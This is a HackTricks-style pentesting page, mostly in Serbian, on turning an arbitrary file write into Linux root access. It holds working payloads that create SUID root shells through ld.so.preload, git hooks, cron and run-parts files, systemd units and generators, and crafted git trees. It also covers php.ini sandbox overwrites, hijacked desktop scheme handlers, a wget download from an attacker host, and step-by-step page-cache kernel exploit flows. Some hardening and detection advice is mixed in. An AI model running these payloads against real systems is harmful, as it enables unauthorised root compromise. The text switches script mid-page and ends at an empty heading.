# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Произвољно уписивање датотеке са правима root корисника

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` је системски списак дељених објеката које динамички повезивач учитава пре осталих дељених објеката. Режим безбедног извршавања примењује додатна ограничења на претходно учитавање, тако да путања до библиотеке као што је `/tmp/pe.so` није универзална техника за SUID бинарне датотеке.\
Ако можете да направите или измените ову датотеку, процес који је учитава учитаће наведenu библиотеку пре осталих дељених објеката, чиме се омогућава извршавање кода у контексту тог процеса.<sup>[[12]](#references)</sup>

На пример: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>OCR излаз као ограничено уписивање датотеке

OCR услуга која омогућава позиваоцу да одабере име сачуване датотеке може претворити препознати текст са слике у примитив за **ограничено уписивање датотеке** . Сачувани бајтови су препознати текст, а не бајтови слике, па проверите да ли OCR излаз садржи синтаксичке грешке. Ако је дозвољено одредиште извршиво преко веба и прихвата име датотеке са наставком `.php`, тај текст може да се изврши када му се приступи. У MakeSense-у, локално доступна OCR апликација сачувала је текст у `/saved/`; њен PHP сервер, покренут са root правима, затим је извршио сачувану датотеку са root правима. Упис је био ограничен на тај директоријум, без доказаног проласка кроз путању.<sup>[[37]](#references)</sup>

Привилегије стечене извршавањем одговарају привилегијама **процеса који послужује PHP**, а не аутоматски привилегијама OCR процеса који уписује датотеку. Проверите мапирање одредишта за извршавање и идентитет процеса у извршном окружењу; OCR процес који уписује датотеку са root правима, упарен са непривилегованим веб сервером, не би покренуо PHP са root правима.<sup>[[37]](#references)</sup> Упоредите са директним [обрасцем отпремања у веб корен](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Git куке

**Git куке** су извршне скрипте које се покрећу поводом догађаја у репозиторијуму, укључујући операције commit и merge. Ако **привилегована скрипта или корисник** обавља те радње, а нападач може да **пише у фасциклу `.git`**, кука се може искористити за **ескалацију привилегија**.<sup>[[13]](#references)</sup>

На пример, могуће је **генерисати скрипту** у Git репозиторијуму, у фасцикли **`.git/hooks`** , тако да се увек извршава приликом прављења новог commit-а:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Пролазак кроз путању при извозу Git стабла са привилегијама

Привилеговани синхронизатор може да избегне checkout и уместо тога наброји уносе у репозиторијуму под утицајем нападача помоћу `git ls-tree`, прочита сваки blob помоћу `git cat-file`, придружи пријављено име путање директоријуму за припрему и сам упише датотеку. То постаје **произвољно уписивање датотеке са привилегијама синхронизатора** када се комбинује `-c safe.directory=*` (чиме се искључује Git-ова провера репозиторијума са другим власником) са изостанком провере да ли је одредиште унутар дозвољеног директоријума. Апсолутно име уноса стабла наводи Python-ов `os.path.join(stage, name)` да одбаци `stage`; релативно име које садржи `../` излази из директоријума када га систем датотека разреши. Пошто апликација материјализује сирово стабло уместо да затражи од Git-а да обави checkout, одбијање имена путање током checkout-а никада не штити место уписа.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Потражите овакав образац кода у root сервисима, тајмерима, агентима за примену, увозницима шаблона и пословима прављења резервних копија и враћања:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Унос стабла се кодира као `<mode> SP <name> NUL <raw object ID>`. Opcija `git hash-object --literally` namerno dozvoljava podatke objekta koje uobičajeno parsiranje ili `git fsck` mogu da odbace, pa se u privremenom klonu može napraviti stablo čije je ime datoteke apsolutna putanja odredišta. Ovaj primer kreira blob datoteke za cron, obavija pripremljeno stablo u komit i pomera granu na njega; za eksploataciju je i dalje potrebno ovlašćenje za ažuriranje repozitorijuma koji koristi privilegovani zadatak, kao i Git server koji prihvata neispravan objekat.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Ojačavanje bezbednosti mora obuhvatiti i prijem podataka u repozitorijum i završnu operaciju nad sistemom datoteka:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Zamenite `safe.directory=*` tačnim spiskom repozitorijuma kojima servis mora da veruje, a obradu repozitorijuma, kad god je moguće, obavljajte bez root privilegija.
- Pre materijalizacije odbacite apsolutna imena i sve komponente `.` ili `..`. Nakon spajanja putanja, kanonizujte je i proverite da odredište ostaje unutar predviđenog korena.
- Izbegavajte trke simboličkih veza između provere i otvaranja: otvarajte relativno u odnosu na deskriptor pouzdanog direktorijuma, a na Linuxu koristite `openat2()` sa `RESOLVE_BENEATH` i `RESOLVE_NO_SYMLINKS` za putanje pod kontrolom napadača.
- Dajte prednost uobičajenom checkout-u u izolovanom direktorijumu umesto ponovnoj implementaciji checkout-a na osnovu izlaza plumbing komandi. Ako je neophodan prijem sirovih objekata, uključite proveru na strani prijema, kao što je `receive.fsckObjects=true`; nemojte ublažavati nalaze `receive.fsck.*` koji se odnose na putanje i koji su potrebni za odbacivanje pripremljenih stabala.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Privilegovano postavljanje konfiguracije

Neki servisi za upravljanje čuvaju željeno stanje sistema u konfiguracionoj datoteci, a zatim ga postavljaju uz povišene privilegije. Na primer, [openmediavault čuva konfiguraciju u datoteci `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), a njegov [RPC interfejs](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) može da primeni promene servisa. Ako nalog sa nižim privilegijama može da upisuje u tu datoteku ili da je zameni, proverite da li može i da zatraži ovlašćeno postavljanje i da li izabrani modul koristi izmenjeno polje kao root. Ključevi SSH naloga, zakazane komande i instalacija paketa imaju različite preduslove; samo prisustvo datoteke ili mogućnost upisa u XML datoteku ne dokazuje nijedno od toga. Proverite dozvole nad datotekom i roditeljskim direktorijumom, grupe korisnika koji poziva i njegova RPC ovlašćenja, instaliranu verziju i stvarnog potrošača, a da tokom popisa ne menjate konfiguraciju niti pozivate operaciju primene.

Definicije akcija Fail2Ban-a u direktorijumu `/etc/fail2ban/action.d/` predstavljaju još jednu granicu privilegovane konfiguracije. Korisnik koji može da upisuje u taj direktorijum i pretražuje ga možda može da zameni definiciju akcije ili doda premošćavanje, ali same dozvole direktorijuma ne dokazuju izvršavanje koda. Potvrdite da omogućeni jail zaista bira pogođenu akciju, da je servis Fail2Ban izvršava sa višim privilegijama i da će doći do ovlašćenog ponovnog učitavanja ili pokretanja i odgovarajućeg događaja zabrane. Nepovezano sudo ovlašćenje za ponovno pokretanje Fail2Ban-a važno je samo ako se odnosi na tačno određeni poziv servisa i ako je izmenjena definicija učitana. [Konfiguracija akcija Fail2Ban-a](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) opisuje odnos između direktorijuma akcija i jail-a; njegova [primerna akcija](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) pokazuje da se `actionban` izvršava prilikom zabrane, sa ovlašćenjima korisnika servisa. Tokom popisa proverite dozvole i efektivnu konfiguraciju, ali nemojte menjati akcije niti pokretati zabrane.

Postoji zasebna granica kada omogućeni Fail2Ban jail koristi akciju slanja pošte obogaćenu WHOIS podacima. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) odnosio se na nepouzdan WHOIS tekst prosleđen GNU mailutils komandi `mail`, čija je obrada escape sekvenci mogla da pokrene komandu. Korisnik sa nižim privilegijama koji može da upisuje u datoteke može da utiče na odgovor ako može da izmeni konfiguraciju za nadjačavanje servera u **izabranom WHOIS klijentu** ; [Debian-ova stranica `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) opisuje jednu takvu datoteku, ali se njena putanja i upotreba razlikuju od instalacije do instalacije. Proverite efektivni zatvor/akciju, identitet servisa, stvarni WHOIS klijent i putanju konfiguracije, implementaciju pošte, kontrolu odgovora i instaliranu ispravku dobavljača ili backport. Sama datoteka WHOIS konfiguracije sa mogućnošću upisa, verzija Fail2Ban-a ili akcija za slanje pošte ne dokazuju ovaj lanac; izbegavajte upite ka spoljnim serverima i pokretanje zabrana tokom pasivnog izviđanja.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Kreiranje TFTP datoteka i privilegovane paketne skripte

Dostupna TFTP usluga može preći granicu kontejnera ili lokalnog korisnika kada njena **efektivna** podešavanja tftpd-hpa rade kao root, izlažu koren sistema datoteka kao direktorijum `--secure` i omogućavaju `--create`. [Priručnik za tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) opisuje opcije za kreiranje i korisnika. Ovo je mogući način za kreiranje nove datoteke u privilegovanom konfiguracionom direktorijumu, uključujući `/etc/apt/apt.conf.d/`; postojeća datoteka ipak može biti zaštićena od zamene. [APT-ov priručnik za konfiguraciju](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) opisuje komande `APT::Update::Pre-Invoke`. Pokretanje `apt update` kao root može postati potrošač sa višim privilegijama **samo ako** pročita novu konfiguracionu datoteku. Potvrdite stvarne argumente i identitet pokrenutog demona, dostupnost i filtriranje mreže, pravila kreiranja u ciljnom direktorijumu, efektivni opseg APT konfiguracije i naknadno privilegovano pokretanje. Sama podrazumevana datoteka, direktorijum za odredište sa mogućnošću upisa ili zakazana APT komanda ne dokazuju čitav put. Pasivna trijaža treba da čita samo lokalnu konfiguraciju i metapodatke u ograničenom obimu, bez otpremanja datoteke ili pokretanja APT-a.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron i vremenske datoteke

Ako možete da **upisujete u datoteke povezane sa cron-om koje root izvršava**, obično možete da pokrenete izvršavanje koda pri sledećem pokretanju zadatka. Zanimljive mete uključuju:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Root-ov sopstveni crontab u `/var/spool/cron/` ili `/var/spool/cron/crontabs/`
- `systemd` tajmeri i servisi koje pokreću

Brze provere:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Uobičajeni načini zloupotrebe:

- **Dodajte novi root cron zadatak** u `/etc/crontab` ili datoteku u `/etc/cron.d/`
- **Zamenite skriptu** koju `run-parts` već izvršava
- **Postavite zadnja vrata u postojeću metu tajmera** izmenom skripte ili binarne datoteke koju pokreće

Primer minimalnog cron korisnog sadržaja:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Ako možete da upisujete samo u cron direktorijum koji koristi `run-parts`, umesto toga tamo postavite izvršnu datoteku:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` obično zanemaruje nazive datoteka koji sadrže tačke, zato izaberite nazive kao što je `backup`, a ne `backup.sh`.<sup>[[15]](#references)</sup>
- Neki sistemi koriste `systemd` tajmere umesto klasičnog cron-a, ali ideja zloupotrebe je ista: **izmenite ono što će root kasnije izvršiti**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Датотеке сервиса и сокета

Ако можете да пишете **`systemd` датотеке јединица** или датотеке на које се оне позивају, можда ћете моћи да покренете код као root поновним учитавањем и покретањем јединице, или чекањем да се активира сервис или сокет.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Проверите и дозволе за писање и претраживање у самом директоријуму системских јединица, укључујући ACL-ове: корисник може да направи нову јединицу у `/etc/systemd/system` чак и када му је ускраћено читање или приказивање садржаја директоријума. Та путања сама по себи ништа не покреће. Проверите да ли ће системски менаџер учитати нову јединицу, да ли позивалац има делотворно овлашћење за покретање као root помоћу команде `systemctl start` или `restart` за њено име (или неки други привилеговани начин активирања), и да ли се сервис покреће под жељеним идентитетом. За већ учитану јединицу која је измењена на диску може бити потребан `daemon-reload`; новоименована јединица учитава се другачије. Пажљиво проверите тачне аргументе и изузетке за sudo пре него што процените да је правило са џокер-знаком за поновно покретање довољно. Погледајте [путању за претрагу systemd јединица](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) и [семантику учитавања и поновног учитавања у systemctl-у](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Занимљиве мете су:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Замене путем додатних конфигурационих датотека у `/etc/systemd/system/<unit>.d/*.conf`
- Скрипте/извршне датотеке сервиса на које упућују `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Путање `EnvironmentFile=` које може да мења root сервис

Brze provere:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Уобичајени начини злоупотребе:

- **Препишите `ExecStart=`** у јединици сервиса у власништву root-а коју можете да измените
- **Додајте замену путем додатне конфигурационе датотеке** са злонамерном директивом `ExecStart=` и претходно уклоните стару
- **Поставите бацкдор у скрипту/извршну датотеку** на коју се јединица већ позива
- **Отмите сервис који активира сокет** изменом одговарајуће датотеке `.service` која се покреће када сокет прими везу

Пример злонамерне замене:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Типичан ток активирања:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Ако не можете сами да поново покренете сервисе, али можете да измените јединицу коју активира сокет, можда је довољно да **сачекате да се клијент повеже** и тако покренете услугу са бацкдором као root.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Директоријуми генератора за systemd

**Системски генератори** су извршне датотеке које системски менаџер покреће пре учитавања датотека јединица, и при покретању система и при поновном учитавању конфигурације. Зато је приступ за писање у директоријум системских генератора (или у постојећи извршни генератор) директан начин за покретање кода као root, који је лако превидети ако се приликом ревизије проверавају само датотеке `*.service` и `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

Уобичајени редослед претраге је `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` и `/usr/lib/systemd/system-generators/` (неке дистрибуције излажу `/lib/systemd/system-generators/` кроз спајање `/usr` стабла). Извршна датотека истог имена у ранијем директоријуму има предност над оном у каснијем. Не мешајте ове **улазне директоријуме извршних датотека** са `/run/systemd/generator`, `/run/systemd/generator.early` и `/run/systemd/generator.late`, који садрже привремени излаз јединица које генеришу генератори.<sup>[[35]](#references)</sup>

Brze provere:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Новостворени генератор мора имати постављену дозволу за извршавање. Ако примитив за упис контролише бајтове, али не и режим дозвола, циљајте постојећи генератор са дозволом за извршавање; скраћивање датотеке на месту обично чува њене метаподатке. Ако је сам директоријум уписив, направите нови унос и означите га као извршан.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Покретање команде `systemctl daemon-reload` над **системским** менаџером захтева одговарајуће овлашћење, али поново покреће све системске генераторе; у супротном сачекајте привилеговано поновно учитавање, операцију управљања пакетима или поновно покретање система. Директоријуми генератора за кориснике, као што је `~/.config/systemd/user-generators/`, извршавају се у менаџеру корисника и сами по себи **не** обезбеђују root привилегије.<sup>[[35]](#references)</sup>

Ради ојачавања безбедности и откривања претњи, проверите сваку компоненту путање и ACL дозволе, а не само завршне битове режима, утврдите основне хеш-вредности генератора и власништво над пакетима, и активирајте упозорење на креирање, преименовање, промене садржаја или дозвола у свим улазним директоријумима системских генератора. Важно је надзирати упис јер једнократни генератор може да се обрише након извршавања, док се стабло генерисаних јединица у `/run/systemd/generator*` поново прави при следећем поновном учитавању.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Препишите рестриктивни `php.ini` који користи привилеговано PHP окружење

Неки прилагођени демони проверавају PHP код који достави корисник тако што покрећу `php` са **ограниченим `php.ini`** (на пример, `disable_functions=exec,system,...`). Ако изоловани код и даље има **било који примитив за упис** (попут `file_put_contents`) и можете да приступите **тачној путањи до `php.ini`** коју користи демон, можете да **препишете ту конфигурацију** како бисте укинули ограничења, а затим пошаљете други терет који се извршава са повишеним привилегијама.<sup>[[2]](#references)</sup>

Uobičajen tok:

1. Први терет преписује конфигурацију изолованог окружења.
2. Други терет извршава код сада када су опасне функције поново омогућене.

Минимални пример (замените путању коју користи демон):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Ако се демон извршава као root (или проверава код користећи путање у власништву root корисника), друго извршавање добија root контекст. То је у суштини **ескалација привилегија преписивањем конфигурације** када изоловано окружење и даље може да уписује датотеке.

### binfmt_misc

`binfmt_misc` излаже регистрације у `/proc/sys/fs/binfmt_misc`; свака регистрација повезује образац типа датотеке са интерпретатором. Утицај на привилегије зависи од тога ко може да мења регистрацију и који процес касније извршава датотеку која одговара обрасцу, па проверите те услове пре него што ово третирате као пут за ескалацију привилегија.<sup>[[21]](#references)</sup>

Извршни помоћни програм са `CAP_DAC_OVERRIDE` може представљати засебан пут за регистрацију ако прихвата податке које контролише позивалац и уписује их у `/proc/sys/fs/binfmt_misc/register`, чак и када позивалац не може непосредно да уписује у тај чвор. Прегледајте како помоћни програм обрађује улаз и уписује податке, али га немојте извршавати током пописивања. Ако регистровано правило користи заставицу `C`, интерпретатор добија акредитиве засноване на бинарној датотеци која одговара правилу; зато SUID датотека у власништву root корисника може покренути интерпретатор који контролише позивалац као root. Проверите монтирање `binfmt_misc` и политику регистрације, ефективну способност помоћног програма, тачно правило и путању до интерпретатора, извршну SUID циљну датотеку и да ли `no_new_privs` или монтирање са опцијом `nosuid` спречава прелаз на SUID привилегије. Sam bit sposobnosti ili ugrađeni niz putanje samo je trag za proveru.<sup>[[21]](#references)</sup> Pogledajte [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) za uslove potiskivanja SUID-a.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Prepisivanje rukovalaca šemama (kao što su http: ili https:)

Desktop okruženja koriste MIME asocijacije i desktop unose da bi izabrala aplikaciju za URI šeme; napadač koji može da piše u odgovarajuće direktorijume korisničke konfiguracije i desktop unosa može da preusmeri te šeme ka pokretaču koji kontroliše. Izmenom datoteke `$HOME/.config/mimeapps.list` tako da rukovaoci HTTP i HTTPS URL-ova upućuju na zlonamernu datoteku (na primer, `x-scheme-handler/http=evil.desktop` i `x-scheme-handler/https=evil.desktop`), klik korisnika može da pokrene taj desktop unos.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root izvršava skripte/binarne datoteke u koje korisnik može da piše

Ako privilegovani tok rada pokrene nešto poput `/bin/sh /home/username/.../script` (ili bilo koju binarnu datoteku unutar direktorijuma u vlasništvu neprivilegovanog korisnika), možete to da otmete:<sup>[[1]](#references)</sup>

- **Otkrivanje izvršavanja:** nadgledajte procese pomoću alata pspy da biste uhvatili trenutke kada root pokreće putanje pod kontrolom korisnika.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Potvrdite mogućnost upisa:** proverite da li su i ciljna datoteka i njen direktorijum u vlasništvu vašeg korisnika ili su upisivi za njega.
- **Otmete cilj:** napravite rezervnu kopiju izvorne binarne datoteke/skripte i postavite korisni teret koji pravi SUID školjku (ili izvršava neku drugu radnju kao root), a zatim vratite dozvole:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Pokrenite privilegovanu radnju** (npr. pritiskom na dugme u korisničkom interfejsu koje pokreće pomoćni program). Kada root ponovo izvrši otetu putanju, preuzmite školjku sa eskaliranim privilegijama pomoću `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Izmena privilegovanih binarnih datoteka samo u kešu stranica

Neke greške u jezgru ne menjaju datoteku **na disku**. Umesto toga, omogućavaju vam da izmenite samo **kopiju u kešu stranica** čitljive datoteke. Ako možete da ciljate binarnu datoteku **setuid** ili onu koju na drugi način izvršava **root** , sledeće izvršavanje može da pokrene bajtove pod kontrolom napadača iz memorije i eskalira privilegije, iako kontrolna suma datoteke na disku ostaje nepromenjena.<sup>[[3]](#references)[[4]](#references)</sup>

Korisno je razmišljati o ovome kao o **primitivu za upis u datoteku samo tokom izvršavanja**:<sup>[[3]](#references)</sup>

- **Disk ostaje čist**: inode i bajtovi na disku se ne menjaju
- **Memorija je izmenjena**: procesi koji čitaju ili izvršavaju keširanu stranicu dobijaju sadržaj izmenjen od strane napadača
- **Efekat je privremen**: izmena nestaje nakon ponovnog pokretanja ili izbacivanja iz keša

Ovaj primitv nalazi se između klasičnog **proizvoljnog upisa u datoteku** i starijih grešaka koje zloupotrebljavaju **keš stranica** , kao što su Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW se oslanjao na trku
- Dirty Pipe je imao ograničenja položaja upisa
- Primitiv koji deluje samo na keš stranica može biti pouzdaniji ako ranjiva putanja omogućava direktan upis u keširane stranice povezane sa datotekom

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Opšti tok eskalacije privilegija

1. Nabavite primitiv jezgra koji može da upisuje u **stranice keša povezane sa datotekama**
2. Iskoristite ga protiv **čitljivog binarnog fajla sa privilegijama** ili druge datoteke koja se izvršava kao root
3. Pokrenite izvršavanje **pre nego što** stranica bude izbačena iz keša
4. Ostvarite izvršavanje koda kao root dok datoteka na disku i dalje izgleda neizmenjeno

Uobičajene mete velike vrednosti:

- **setuid-root** binarni fajlovi
- Pomoćni programi koje pokreću **root servisi**
- Binarni fajlovi koji se često izvršavaju iz **kontejnera koji dele jezgro hosta/keš stranica**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Primer putanje AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) je dobar primer ove klase. Ranjiva putanja bila je u Linux korisničkom API-ju za kriptografiju (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` može da prenese reference na stranice keša stranica iz čitljive datoteke u kripto TX scatterlistu
- putanja za dešifrovanje `algif_aead` na istom mestu ponovo je koristila izvorne i odredišne baferе
- `authencesn` je zatim upisivao u oblast odredišne oznake
- kada je ta oblast i dalje upućivala na stranice keša stranica potkrepljene datotekom, upis se našao u **kešu stranica ciljne datoteke**

Dakle, zanimljiva tehnika nije sam CVE, već obrazac:

- **proslediti stranice keša potkrepljene datotekom podsistemu jezgra**
- navesti podsistem da ih **tretira kao izlaz koji može da menja**
- pokrenuti malu, kontrolisanu izmenu u memoriji

Javno dostupan PoC koristio je ponovljene **upise od 4 bajta** da bi u memoriji izmenio `/usr/bin/su`, a zatim ga izvršio.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Primer putanje kloniranja ESP / XFRM + netfilter TEE

DirtyClone (CVE-2026-43503) prikazuje drugu varijantu istog obrasca **upisa kao root samo u keš stranica** , ali ovog puta je odredište **dešifrovanje IPsec ESP-a** , a ne `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Važna tehnika je **korak prikrivanja porekla metapodataka**:

- `splice()` ubacuje **stranicu keša stranica potkrepljenu datotekom, samo za čitanje** u ESP-in-UDP paket
- prvobitna mera za ublažavanje DirtyFrag-a označavala je taj skb sa `SKBFL_SHARED_FRAG` kako bi `esp_input()` **napravio kopiju pre dešifrovanja**
- netfilter `TEE` duplira paket preko `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- klon zadržava **istu referencu na keš fizičke stranice** , ali gubi `SKBFL_SHARED_FRAG`
- `esp_input()` zatim smatra da je klon bezbedan i obavlja **dešifrovanje `cbc(aes)` na mestu** nad stranicom koja je podržana datotekom

Zato pouka za recenzente prevazilazi ovaj CVE: ako mera ublažavanja zavisi od **metapodataka skb/stranice** da bi utvrdila da li operacija prvo mora da napravi kopiju, svaki **put kloniranja/kopiranja koji zadržava pozadinsku stranicu, ali odbacuje metapodatke** može neprimetno ponovo da otvori mogućnost upisa.

Uobičajen tok eksploatacije:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` da bi se dobio **`CAP_NET_ADMIN` unutar privatnog mrežnog imenskog prostora**
2. aktivirati loopback i instalirati **netfilter `TEE` pravilo** u `mangle/OUTPUT`
3. instalirati **XFRM ESP transportne SA-ove** putem interfejsa `NETLINK_XFRM`
4. kodirati svaku ciljnu reč od 4 bajta u polju SA `seq_hi` (trik za izbor reči iz DirtyFrag-a)
5. poslati spojeni ESP-in-UDP paket kako bi **TEE klon** stigao do funkcije `esp_input()` i obavio dešifrovanje **na mestu**
6. ponavljati dok kopija `/usr/bin/su` u kešu stranica ili neke druge privilegovane izvršne datoteke ne sadrži kod koji kontroliše napadač

U praksi, uticaj je isti kao u primeru sa `AF_ALG`: datoteka na disku ostaje netaknuta, ali `execve()` koristi **izmenjene bajtove keša stranica** i daje pristup root nalogu.<sup>[[8]](#references)[[9]](#references)</sup>

Korisne provere izloženosti ovoj varijanti:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Kratkoročno smanjenje površine za napad i ovde zavisi od konkretnog puta: nadogradnja na kernel koji sadrži `48f6a5356a33` popravlja put kloniranja, dok blokiranje automatskog učitavanja `xt_TEE` uklanja **korak za prikrivanje zastavice** , a blokiranje `esp4` / `esp6` uklanja **odredište dešifrovanja**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Provera izloženosti i potraga za tragovima

Ako sumnjate na ovu klasu grešaka, nemojte se oslanjati samo na provere integriteta diska. Proverite i:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Vrednosti konfiguracije u nastavku razlikuju učitavajući interfejs od onog ugrađenog u kernel; pravila za izgradnju kriptografskih komponenti povezuju `CONFIG_CRYPTO_USER_API_AEAD` sa `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` se može učitati i ukloniti kao modul
- `CONFIG_CRYPTO_USER_API_AEAD=y`: interfejs je ugrađen u kernel
- setuid binarne datoteke dobre su mete jer izmena samo keša stranica može biti dovoljna da se od lokalnog pristupa dobije root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Smanjenje površine za napad na putu `algif_aead`

